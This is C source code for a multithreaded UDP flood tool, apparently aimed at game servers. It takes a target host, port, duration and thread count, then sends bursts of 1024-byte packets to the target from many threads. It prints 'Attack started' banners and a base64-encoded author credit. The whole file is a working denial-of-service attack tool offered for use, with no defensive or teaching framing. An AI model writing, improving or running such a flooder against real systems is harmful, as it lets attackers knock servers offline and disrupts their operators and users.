#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <ctype.h>

// ANSI Color Codes
#define RED     "\x1b[31m"
#define GREEN   "\x1b[32m"
#define YELLOW  "\x1b[33m"
#define BLUE    "\x1b[34m"
#define MAGENTA "\x1b[35m"
#define CYAN    "\x1b[36m"
#define RESET   "\x1b[0m"  // Reset color

#define PAYLOAD_SIZE 1024  // Packet size
#define BURST_COUNT 50     // Packets per burst
#define SLEEP_MS 100       // Sleep between bursts (ms)
#define WATERMARK "KioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKgoqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqClRISVMgU0NSSVBUIElTIE1BREUgQlkgQEF0aW5ubl8wMApUSElTIFNDUklQVCBJUyBNQURFIEJZIEBBdGlubm5fMDAKVEhJUyBTQ1JJUFQgSVMgTUFERSBCWSBAQXRpbm5uXzAwClRISVMgU0NSSVBUIElTIE1BREUgQlkgQEF0aW5ubl8wMApUSElTIFNDUklQVCBJUyBNQURFIEJZIEBBdGlubm5fMDAKKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKgoqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKg=="

// Base64 Decoder
void base64_decode(const char *encoded, char *decoded) {
    const char *base64_chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    int i = 0, j = 0, in_len = strlen(encoded);
    int in_ = 0;
    unsigned char char_array_4[4], char_array_3[3];

    while (in_len-- && (encoded[in_] != '=') && (isalnum(encoded[in_]) || (encoded[in_] == '+') || (encoded[in_] == '/'))) {
        char_array_4[i++] = encoded[in_]; in_++;
        if (i == 4) {
            for (i = 0; i < 4; i++) {
                char_array_4[i] = strchr(base64_chars, char_array_4[i]) - base64_chars;
            }
            char_array_3[0] = (char_array_4[0] << 2) + ((char_array_4[1] & 0x30) >> 4);
            char_array_3[1] = ((char_array_4[1] & 0xf) << 4) + ((char_array_4[2] & 0x3c) >> 2);
            char_array_3[2] = ((char_array_4[2] & 0x3) << 6) + char_array_4[3];

            for (i = 0; i < 3; i++) {
                decoded[j++] = char_array_3[i];
            }
            i = 0;
        }
    }
    decoded[j] = '\0';
}

// Display Watermark at Startup
void show_watermark() {
    char decoded[512];
    base64_decode(WATERMARK, decoded);
    printf(YELLOW "%s\n" RESET, decoded);
}

void usage() {
    printf(RED "Usage: ./bgmi <HOST> <PORT> <TIME> <THREADS>\n" RESET);
    exit(1);
}

struct thread_data {
    char *ip;
    int port;
    struct timespec end_time;
};

// Optimize socket buffer size
void optimize_socket_buffer(int sock) {
    int opt_size = 2 * 1024 * 1024;  // 2MB buffer
    if (setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &opt_size, sizeof(opt_size)) < 0) {
        perror("Failed to set socket buffer size");
    }
}

// Attack function with burst sending
void *attack(void *arg) {
    struct thread_data *data = (struct thread_data *)arg;
    int sock;
    struct sockaddr_in server_addr;
    char payload[PAYLOAD_SIZE];

    if ((sock = socket(AF_INET, SOCK_DGRAM, 0)) < 0) {
        perror("Socket creation failed");
        pthread_exit(NULL);
    }

    optimize_socket_buffer(sock);

    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(data->port);
    server_addr.sin_addr.s_addr = inet_addr(data->ip);

    memset(payload, 'A', PAYLOAD_SIZE);  // Fill payload with 'A'

    struct timespec now;
    // Configure sleep time for burst intervals
    struct timespec sleep_time;
    sleep_time.tv_sec = SLEEP_MS / 1000;
    sleep_time.tv_nsec = (SLEEP_MS % 1000) * 1000000L;

    printf(MAGENTA "[Thread %ld] Started attack on %s:%d\n" RESET, pthread_self(), data->ip, data->port);

    while (1) {
        clock_gettime(CLOCK_MONOTONIC, &now);
        if (now.tv_sec > data->end_time.tv_sec || 
            (now.tv_sec == data->end_time.tv_sec && now.tv_nsec >= data->end_time.tv_nsec)) {
            break;
        }

        // Send burst of packets
        for (int i = 0; i < BURST_COUNT; i++) {
            sendto(sock, payload, PAYLOAD_SIZE, 0, (struct sockaddr *)&server_addr, sizeof(server_addr));
        }

        // Sleep between bursts to reduce CPU load
        nanosleep(&sleep_time, NULL);
    }

    printf(CYAN "[Thread %ld] Attack finished\n" RESET, pthread_self());
    close(sock);
    free(data);
    pthread_exit(NULL);
}

// Create thread pool
void create_thread_pool(int threads, char *ip, int port, int duration) {
    pthread_t *thread_ids = malloc(threads * sizeof(pthread_t));
    if (!thread_ids) {
        perror("Memory allocation failed");
        exit(1);
    }

    struct timespec end_time;
    clock_gettime(CLOCK_MONOTONIC, &end_time);
    end_time.tv_sec += duration;

    for (int i = 0; i < threads; i++) {
        struct thread_data *data = malloc(sizeof(struct thread_data));
        if (!data) {
            perror("Memory allocation failed");
            free(thread_ids);
            exit(1);
        }

        data->ip = ip;
        data->port = port;
        data->end_time = end_time;

        if (pthread_create(&thread_ids[i], NULL, attack, (void *)data) != 0) {
            perror("Thread creation failed");
            free(data);
            free(thread_ids);
            exit(1);
        }
    }

    for (int i = 0; i < threads; i++) {
        pthread_join(thread_ids[i], NULL);
    }

    free(thread_ids);
}

int main(int argc, char *argv[]) {
    show_watermark();  // Display watermark before execution

    if (argc != 5) {
        usage();
    }

    char *ip = argv[1];
    int port = atoi(argv[2]);
    int duration = atoi(argv[3]);
    int threads = atoi(argv[4]);

    printf(BLUE "Attack started on %s:%d for %d seconds with %d threads\n" RESET, ip, port, duration, threads);
    printf(GREEN "Using burst mode: %d packets/burst, %d ms between bursts\n" RESET, BURST_COUNT, SLEEP_MS);

    create_thread_pool(threads, ip, port, duration);

    printf(CYAN "\nAttack finished\n" RESET);
    return 0;
}